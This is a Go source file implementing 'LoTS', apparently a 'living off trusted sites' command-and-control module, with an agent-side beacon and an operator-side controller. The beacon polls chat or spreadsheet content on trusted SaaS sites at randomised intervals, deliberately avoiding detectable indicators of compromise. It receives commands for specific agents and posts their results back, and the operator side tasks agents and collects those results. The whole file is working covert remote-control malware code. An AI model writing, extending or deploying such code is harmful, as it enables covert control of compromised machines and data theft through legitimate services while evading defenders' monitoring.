package lots

import (
	"context"
	"crypto/rand"
	"encoding/json"
	"math/big"
	"sync"
	"time"

	"internal/sync-mesh/pkg/logger"
	"internal/sync-mesh/pkg/safego"
)

// Direction tags separate operator→agent commands from agent→operator results
// on a shared channel, so neither side ever consumes its own messages.
const (
	dirCmd = "cmd"
	dirRes = "res"
)

// ctrlFrame is the plaintext structure sealed into every LoTS message. Agent
// scoping lets one channel serve several agents: a command carries the target
// agent's ID, a result carries the reporting agent's ID.
type ctrlFrame struct {
	Dir   string `json:"d"`
	Agent string `json:"a"`
	ID    string `json:"i"`
	Data  string `json:"p"`
}

// Command is an operator→agent command delivered by the beacon.
type Command struct {
	CmdID   string
	Payload string
}

// Result is an agent→operator result read by the operator side.
type Result struct {
	CmdID   string
	AgentID string
	Payload string
}

// cryptoRandDuration returns a uniform random duration in [min,max] using
// crypto/rand (no math/rand seeding IoC, matching pkg/polling).
func cryptoRandDuration(min, max time.Duration) time.Duration {
	if max <= min {
		return min
	}
	span := int64(max - min)
	n, err := rand.Int(rand.Reader, big.NewInt(span))
	if err != nil {
		return min
	}
	return min + time.Duration(n.Int64())
}

// --------------------------------------------------------------------------
// Beacon — agent side
// --------------------------------------------------------------------------

// BeaconConfig configures an agent-side LoTS beacon.
type BeaconConfig struct {
	Channel     *Channel
	AgentID     string
	MinInterval time.Duration // default 30s
	MaxInterval time.Duration // default 5m
}

// Beacon polls a LoTS channel on a jittered interval, surfaces operator commands
// on Commands(), and posts queued results back through the same channel. Its
// API mirrors polling.Client so rascal can drive it with the same loop.
//
// LoTS is a deliberately low-and-slow fallback: SaaS rate limits and the
// low-bandwidth, high-latency nature of hiding in chat/spreadsheet content mean
// the default interval is minutes, not seconds. It is meant for resilience when
// the mesh and the HTTPS polling fallback are both unavailable, not for
// interactive tasking.
type Beacon struct {
	cfg     BeaconConfig
	ctx     context.Context
	cancel  context.CancelFunc
	cmdCh   chan Command
	mu      sync.Mutex
	seen    map[string]bool // command IDs already delivered
	results []ctrlFrame     // agent→operator results awaiting post
}

// NewBeacon builds a beacon. Channel and AgentID are required.
func NewBeacon(cfg BeaconConfig) *Beacon {
	if cfg.MinInterval == 0 {
		cfg.MinInterval = 30 * time.Second
	}
	if cfg.MaxInterval == 0 {
		cfg.MaxInterval = 5 * time.Minute
	}
	ctx, cancel := context.WithCancel(context.Background())
	return &Beacon{
		cfg:    cfg,
		ctx:    ctx,
		cancel: cancel,
		cmdCh:  make(chan Command, 64),
		seen:   make(map[string]bool),
	}
}

// Commands returns the channel of operator commands addressed to this agent.
func (b *Beacon) Commands() <-chan Command { return b.cmdCh }

// SendResult queues a result to be posted on the next beacon tick.
func (b *Beacon) SendResult(cmdID, payload string) {
	b.mu.Lock()
	b.results = append(b.results, ctrlFrame{Dir: dirRes, Agent: b.cfg.AgentID, ID: cmdID, Data: payload})
	b.mu.Unlock()
}

// Start begins the beacon loop in a supervised goroutine.
func (b *Beacon) Start() {
	safego.Go("lots-beacon", b.loop)
}

// Stop halts the beacon loop.
func (b *Beacon) Stop() { b.cancel() }

func (b *Beacon) loop() {
	for {
		b.tick()
		delay := cryptoRandDuration(b.cfg.MinInterval, b.cfg.MaxInterval)
		select {
		case <-b.ctx.Done():
			return
		case <-time.After(delay):
		}
	}
}

// tick performs one beacon cycle: post any queued results, then fetch and
// dispatch new operator commands. Failures are logged at debug and retried on
// the next cycle — a trusted site being briefly unreachable is expected.
func (b *Beacon) tick() {
	b.flushResults()

	payloads, err := b.cfg.Channel.Recv(b.ctx)
	if err != nil {
		logger.Debug("lots beacon %s: recv: %v", b.cfg.Channel.Name(), err)
		return
	}
	for _, raw := range payloads {
		var f ctrlFrame
		if err := json.Unmarshal(raw, &f); err != nil {
			continue // not a control frame (or a different schema)
		}
		if f.Dir != dirCmd {
			continue // ignore results and anything not addressed to agents
		}
		if f.Agent != "" && f.Agent != b.cfg.AgentID {
			continue // command for a different agent on a shared channel
		}
		b.mu.Lock()
		fresh := !b.seen[f.ID]
		if fresh {
			b.seen[f.ID] = true
		}
		b.mu.Unlock()
		if !fresh {
			continue
		}
		select {
		case b.cmdCh <- Command{CmdID: f.ID, Payload: f.Data}:
		case <-b.ctx.Done():
			return
		}
	}
}

func (b *Beacon) flushResults() {
	b.mu.Lock()
	pending := b.results
	b.results = nil
	b.mu.Unlock()

	var unsent []ctrlFrame
	for _, f := range pending {
		plain, err := json.Marshal(f)
		if err != nil {
			continue
		}
		if err := b.cfg.Channel.Send(b.ctx, plain); err != nil {
			logger.Debug("lots beacon %s: send result %s: %v", b.cfg.Channel.Name(), f.ID, err)
			unsent = append(unsent, f) // requeue for the next tick
		}
	}
	if len(unsent) > 0 {
		b.mu.Lock()
		b.results = append(unsent, b.results...)
		b.mu.Unlock()
	}
}

// --------------------------------------------------------------------------
// Operator — controller side
// --------------------------------------------------------------------------

// Operator is the controller-side counterpart of Beacon: it tasks agents by
// posting commands and collects results, over the same LoTS channel. It is
// synchronous (no background loop) so the controller can drive it from a REPL
// command; ReadResults dedups so repeated calls only surface new results.
type Operator struct {
	channel *Channel
	mu      sync.Mutex
	seen    map[string]bool // result "agent:cmdID" keys already returned
}

// NewOperator wraps a channel for controller-side use.
func NewOperator(channel *Channel) *Operator {
	return &Operator{channel: channel, seen: make(map[string]bool)}
}

// QueueCommand posts a command for agentID (empty = broadcast to any agent on
// the channel). cmdID lets the operator correlate the eventual result.
func (o *Operator) QueueCommand(ctx context.Context, agentID, cmdID, payload string) error {
	plain, err := json.Marshal(ctrlFrame{Dir: dirCmd, Agent: agentID, ID: cmdID, Data: payload})
	if err != nil {
		return err
	}
	return o.channel.Send(ctx, plain)
}

// ReadResults fetches recent content and returns agent results not seen before.
func (o *Operator) ReadResults(ctx context.Context) ([]Result, error) {
	payloads, err := o.channel.Recv(ctx)
	if err != nil {
		return nil, err
	}
	var out []Result
	for _, raw := range payloads {
		var f ctrlFrame
		if err := json.Unmarshal(raw, &f); err != nil {
			continue
		}
		if f.Dir != dirRes {
			continue
		}
		key := f.Agent + ":" + f.ID
		o.mu.Lock()
		fresh := !o.seen[key]
		if fresh {
			o.seen[key] = true
		}
		o.mu.Unlock()
		if fresh {
			out = append(out, Result{CmdID: f.ID, AgentID: f.Agent, Payload: f.Data})
		}
	}
	return out, nil
}
